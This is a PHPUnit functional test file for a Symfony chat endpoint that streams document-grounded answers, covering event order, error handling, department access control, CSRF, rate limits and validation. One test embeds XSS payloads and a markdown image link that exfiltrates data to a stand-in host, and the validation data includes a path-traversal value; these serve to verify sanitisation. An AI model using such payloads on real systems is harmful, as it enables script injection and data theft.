<?php

declare(strict_types=1);

namespace App\Tests\Functional\KnowledgeRetrieval;

use App\IdentityAccess\Application\Security\SecurityContextProvider;
use App\KnowledgeRetrieval\Application\Chat\AskQuestion;
use App\KnowledgeRetrieval\Application\Chat\ChatOrchestrator;
use App\KnowledgeRetrieval\Domain\Completion\AbortSignal;
use App\KnowledgeRetrieval\Domain\Completion\Exception\ChatModelUnavailable;
use App\KnowledgeRetrieval\Domain\Search\RelevancePolicy;
use PHPUnit\Framework\Attributes\DataProvider;
use Symfony\Component\DomCrawler\Crawler;
use Symfony\Component\HttpKernel\Profiler\Profiler;
use Symfony\Component\RateLimiter\RateLimiterFactoryInterface;

final class ChatStreamTest extends ChatWebTestCase
{
    // Respuesta

    public function testStreamsSourcesThenTokensThenTheFinalAnswer(): void
    {
        $this->logInAs('ana@empresa.es');
        // La cadena vacía es el latido del modelo.
        $this->model()->willAnswer('', 'Cuesta 520 euros', '', ' al mes [1].');

        $this->ask();

        self::assertSame(['start', 'sources', 'token', 'token', 'done'], array_column($this->streamEvents(), 'type'));
        self::assertSame(2, substr_count($this->streamBody(), ": ping\n\n"));
        self::assertResponseHeaderSame('Content-Type', 'text/event-stream; charset=UTF-8');
        self::assertResponseHeaderSame('X-Accel-Buffering', 'no');
        self::assertStringContainsString('no-store', (string) $this->client->getResponse()->headers->get('Cache-Control'));

        self::assertSame(1, $this->streamEvent('sources')['count']);
        self::assertStringContainsString(self::COM_TEXT, $this->html('sources'));
        self::assertSame('completed', $this->streamEvent('done')['status']);

        $answer = new Crawler($this->html('done'));
        self::assertSame('Cuesta 520 euros al mes [1].', $answer->filter('[data-test=answer]')->text());
        $badge = $answer->filter('[data-test=answer] button.citation');
        self::assertSame(['citations#show', '1'], [$badge->attr('data-action'), $badge->attr('data-citations-number-param')]);
        $source = $answer->filter('[data-test=source]');
        self::assertSame('1', $source->attr('data-citation-source'));
        self::assertStringContainsString('Tarifas 2027.pdf', $source->text());
        self::assertSame('Subida manual', $source->filter('[data-test=source-type]')->text());
        self::assertSame('/documents/'.self::COM_DOCUMENT.'/download', $source->filter('[data-test=source-download]')->attr('href'));
    }

    public function testContinuesTheSameConversation(): void
    {
        $this->logInAs('ana@empresa.es');
        $this->ask();
        $id = $this->conversationId();

        $this->ask('¿Y al año?', ['conversationId' => $id]);

        self::assertSame($id, $this->conversationId());
        self::assertSame(4, $this->messageCount());
    }

    public function testRefusesWithoutCallingTheModel(): void
    {
        $this->logInAs('ana@empresa.es');
        $this->connection()->executeStatement('UPDATE document_chunks SET embedding = ?', ['['.implode(',', [0, 1, ...array_fill(0, 766, 0)]).']']);

        $this->ask('¿Qué tiempo hace en Marte?');

        self::assertSame(['start', 'sources', 'done'], array_column($this->streamEvents(), 'type'));
        self::assertSame(0, $this->streamEvent('sources')['count']);
        self::assertSame('refused', $this->streamEvent('done')['status']);
        self::assertStringContainsString(RelevancePolicy::REFUSAL, $this->html('done'));
        self::assertSame([], $this->model()->prompts);
    }

    public function testKeepsTheSourcesWhenTheModelFails(): void
    {
        $this->logInAs('ana@empresa.es');
        $this->model()->willAnswer(ChatModelUnavailable::unreachable('http://ollama:11434 caído'));

        $this->ask();

        self::assertSame(['start', 'sources', 'error'], array_column($this->streamEvents(), 'type'));
        self::assertSame('unreachable', $this->streamEvent('error')['reason']);
        $error = new Crawler($this->html('error'));
        self::assertSame(self::COM_TEXT, $error->filter('details[open] [data-test=source-excerpt]')->text());
        self::assertCount(1, $error->filter('[data-test=retry]'));
        self::assertStringNotContainsString('11434', $this->streamBody());

        // Lo mismo al volver a abrir la conversación.
        $page = $this->client->request('GET', '/chat/'.$this->conversationId());
        self::assertSame(self::COM_TEXT, $page->filter('[data-status=failed] details[open] [data-test=source-excerpt]')->text());
        self::assertCount(1, $page->filter('[data-status=failed] [data-test=retry]'));
    }

    public function testUnexpectedErrorEndsTheStreamWithoutDetails(): void
    {
        $this->logInAs('ana@empresa.es');
        $this->model()->willAnswer('Cuesta', new \RuntimeException('SQLSTATE secreto'));

        $this->ask();

        self::assertSame(['start', 'sources', 'token', 'error'], array_column($this->streamEvents(), 'type'));
        self::assertSame('internal', $this->streamEvent('error')['reason']);
        self::assertStringNotContainsString('SQLSTATE', $this->streamBody());
        self::assertSame('failed', $this->connection()->fetchOne("SELECT status FROM chat_messages WHERE role = 'assistant'"));
    }

    public function testWarnsWhenOnlyWordsWereSearched(): void
    {
        $this->logInAs('ana@empresa.es');
        $this->setChunk(self::COM_DOCUMENT, 'La bomba AX-200B cuesta 90 euros.');
        $this->embedder()->isDown = true;

        $this->ask('¿Cuánto cuesta la AX-200B?');

        self::assertTrue($this->streamEvent('sources')['lexicalOnly']);
        self::assertStringContainsString('data-test="lexical-only"', $this->html('done'));
    }

    // Contenido hostil

    public function testHostileContentIsNeutralized(): void
    {
        $this->logInAs('ana@empresa.es');
        $attack = '<script>alert(1)</script> ![exfil](https://malo.example/?d=secreto) <img src=x onerror=alert(2)>';
        $this->setChunk(self::COM_DOCUMENT, 'El plan Avanzado cuesta 520 euros. '.$attack);
        $this->connection()->executeStatement('UPDATE documents SET original_filename = ? WHERE id = ?', ['<b onclick=x>Tarifas.pdf', self::COM_DOCUMENT]);
        $this->model()->willAnswer('Cuesta 520 euros [1]. '.$attack);


        $this->ask();
        $events = $this->streamEvents();
        $streamed = $this->html('sources').$this->html('done');

        $page = $this->client->request('GET', '/chat/'.$this->conversationId());
        self::assertResponseIsSuccessful();
        foreach ([$streamed, $page->filter('.chat-thread')->html()] as $html) {
            $content = new Crawler('<main>'.$html.'</main>');
            self::assertCount(0, $content->filter('script, img, iframe, [onerror], [onclick], [href*="malo.example"], [src]'));
            self::assertStringContainsString('<script>alert(1)</script>', $content->filter('[data-test=answer]')->text());
            self::assertStringContainsString('![exfil](https://malo.example', $content->filter('[data-test=source-excerpt]')->last()->text());
            self::assertStringContainsString('<b onclick=x>', $content->filter('.source-title')->last()->text());
        }
        // El texto en bruto del modelo solo viaja en token, como JSON, y nunca
        // como HTML.
        foreach ($events as $event) {
            self::assertSame('token' === $event['type'], isset($event['data']['text']), $event['type']);
        }
    }

    // Acceso

    public function testAnonymousIsRedirectedToLogin(): void
    {
        $this->ask(token: 'x');

        self::assertRedirectsToLogin($this->client);
    }

    public function testForeignDepartmentIsForbiddenEvenForAnAdmin(): void
    {
        foreach (['ana@empresa.es' => self::DIR, 'admin@empresa.es' => self::COM] as $email => $department) {
            $this->logInAs($email);
            $this->ask(extra: ['departmentId' => $department]);
            $this->assertJsonError(403, 'department_not_authorized');
            $this->client->getCookieJar()->clear();
        }

        self::assertSame([], $this->model()->prompts);
        self::assertSame(0, $this->messageCount());
    }

    public function testChosenDepartmentLimitsTheSearch(): void
    {
        $this->addAnaToDir();
        $this->logInAs('ana@empresa.es');

        $this->ask();
        self::assertSame(2, $this->streamEvent('sources')['count']);

        $this->ask(extra: ['departmentId' => self::COM]);
        self::assertSame(1, $this->streamEvent('sources')['count']);
        self::assertStringNotContainsString(self::DIR_TEXT, $this->streamBody());
    }

    public function testAnswersOnlyFromOwnDepartments(): void
    {
        $this->logInAs('ana@empresa.es');

        $this->ask('¿Dónde se abre la sede de Lugo?');

        self::assertStringNotContainsString(self::DIR_TEXT, $this->streamBody());
        self::assertStringNotContainsString(self::DIR_TEXT, $this->model()->lastPrompt());
    }

    public function testForeignConversationIsNotFoundEvenForAnAdmin(): void
    {
        $this->logInAs('ana@empresa.es');
        $this->ask();
        $id = $this->conversationId();
        $this->client->getCookieJar()->clear();

        $this->logInAs('admin@empresa.es');
        $this->ask(extra: ['conversationId' => $id]);

        $this->assertJsonError(404, 'conversation_not_found');
        self::assertSame(2, $this->messageCount());
    }

    // CSRF, validación y límites

    public function testRequiresAValidCsrfToken(): void
    {
        $this->logInAs('ana@empresa.es');

        foreach (['', 'falso'] as $token) {
            $this->ask(token: $token);
            $this->assertJsonError(403, 'invalid_csrf_token');
        }
        self::assertSame(0, $this->messageCount());
    }

    /**
     * @param array<string, mixed> $extra
     */
    #[DataProvider('invalidQuestions')]
    public function testRejectsInvalidQuestions(string $question, array $extra): void
    {
        $this->logInAs('ana@empresa.es');

        $this->ask($question, $extra);

        self::assertResponseStatusCodeSame(422);
        self::assertSame(0, $this->messageCount());
    }

    /**
     * @return iterable<string, array{string, array<string, mixed>}>
     */
    public static function invalidQuestions(): iterable
    {
        yield 'vacía' => [" \n ", []];
        yield 'demasiado larga' => [str_repeat('a', 2001), []];
        yield 'solo caracteres de control' => ["\u{200B}\u{200B}", []];
        yield 'conversación que no es un UUID' => ['Hola', ['conversationId' => '../etc']];
        yield 'departamento que no es un UUID' => ['Hola', ['departmentId' => 'COM']];
    }

    public function testOnlyAcceptsJson(): void
    {
        $this->logInAs('ana@empresa.es');

        $this->client->request('POST', '/chat/stream', ['question' => 'Hola']);

        self::assertResponseStatusCodeSame(415);
    }

    public function testRateLimitIsPerUser(): void
    {
        $limiter = self::getContainer()->get('limiter.chat_stream');
        \assert($limiter instanceof RateLimiterFactoryInterface);
        self::assertTrue($limiter->create(self::ANA)->consume(10)->isAccepted());
        $this->logInAs('ana@empresa.es');

        $this->ask();

        $this->assertJsonError(429, 'rate_limited');
        self::assertGreaterThan(0, (int) $this->client->getResponse()->headers->get('Retry-After'));
        self::assertSame(0, $this->messageCount());

        $this->client->getCookieJar()->clear();
        $this->logInAs('carlos@empresa.es');
        $this->ask();
        self::assertSame('completed', $this->streamEvent('done')['status']);
    }

    public function testOnlyOneAnswerAtATime(): void
    {
        $chat = self::getContainer()->get('test.chat_orchestrator');
        $contexts = self::getContainer()->get(SecurityContextProvider::class);
        \assert($chat instanceof ChatOrchestrator && $contexts instanceof SecurityContextProvider);
        $open = $chat->ask(new AskQuestion($contexts->forUser(self::ANA), 'Otra pestaña'), new AbortSignal());
        $this->logInAs('ana@empresa.es');

        $this->ask();

        $this->assertJsonError(409, 'answer_in_progress');
        self::assertSame(2, $this->messageCount());
        unset($open);
    }

    /**
     * Un corte eléctrico o un kill no dejan cerrar la respuesta: al minuto sin
     * latidos, la siguiente pregunta la cierra en lugar de recibir un 409.
     */
    public function testOrphanAnswerDoesNotBlockTheUser(): void
    {
        $chat = self::getContainer()->get('test.chat_orchestrator');
        $contexts = self::getContainer()->get(SecurityContextProvider::class);
        \assert($chat instanceof ChatOrchestrator && $contexts instanceof SecurityContextProvider);
        $orphan = $chat->ask(new AskQuestion($contexts->forUser(self::ANA), 'Se cortó'), new AbortSignal());
        $this->logInAs('ana@empresa.es');

        $this->connection()->executeStatement("UPDATE chat_messages SET created_at = now() - INTERVAL '10 minutes', heartbeat_at = now() - INTERVAL '5 seconds' WHERE status = 'streaming'");
        $this->ask();
        $this->assertJsonError(409, 'answer_in_progress');

        $this->connection()->executeStatement("UPDATE chat_messages SET heartbeat_at = now() - INTERVAL '70 seconds' WHERE status = 'streaming'");
        $this->ask();
        self::assertSame('completed', $this->streamEvent('done')['status']);
        self::assertSame(
            ['completed' => 1, 'failed' => 1],
            $this->connection()->fetchAllKeyValue("SELECT status, count(*) FROM chat_messages WHERE role = 'assistant' GROUP BY status ORDER BY status"),
        );
        unset($orphan);
    }

    /**
     * FrankenPHP corta cada petición a los 30 segundos. En modo worker, el
     * límite que se cambia sigue puesto en las peticiones siguientes.
     */
    public function testTheStreamHasItsOwnTimeLimitAndRestoresTheOther(): void
    {
        $this->logInAs('ana@empresa.es');
        $token = $this->chatToken();
        $during = null;
        $this->model()->onStream = static function () use (&$during): void {
            $during = (int) \ini_get('max_execution_time');
        };

        set_time_limit(30);
        try {
            $this->ask(token: $token);
            $after = (int) \ini_get('max_execution_time');
        } finally {
            set_time_limit(0);
        }

        self::assertSame('completed', $this->streamEvent('done')['status']);
        // Más que los diez minutos que ChatOrchestrator deja generar.
        self::assertGreaterThan(600, $during);
        self::assertSame(30, $after);
    }

    // Profiler

    public function testProfilerNeverStoresTheStream(): void
    {
        $profiler = self::getContainer()->get('profiler');
        \assert($profiler instanceof Profiler);
        $profiler->purge();
        $this->logInAs('ana@empresa.es');
        $token = $this->chatToken();

        // Control: en otra ruta sí se guarda, así que la prueba mide algo.
        $this->client->enableProfiler();
        $this->client->request('GET', '/documents');
        self::assertCount(1, $profiler->find(null, '/documents', 10, null, null, null));

        // Respuesta completa, pregunta no válida, token falso y sin sesión.
        $this->client->enableProfiler();
        $this->ask(token: $token);
        self::assertSame('completed', $this->streamEvent('done')['status']);
        $this->client->enableProfiler();
        $this->ask(str_repeat('a', 2001), token: $token);
        $this->client->enableProfiler();
        $this->ask(token: 'falso');
        $this->client->getCookieJar()->clear();
        $this->client->enableProfiler();
        $this->ask(token: 'falso');

        self::assertSame([], $profiler->find(null, '/chat/stream', 10, null, null, null));
    }
}
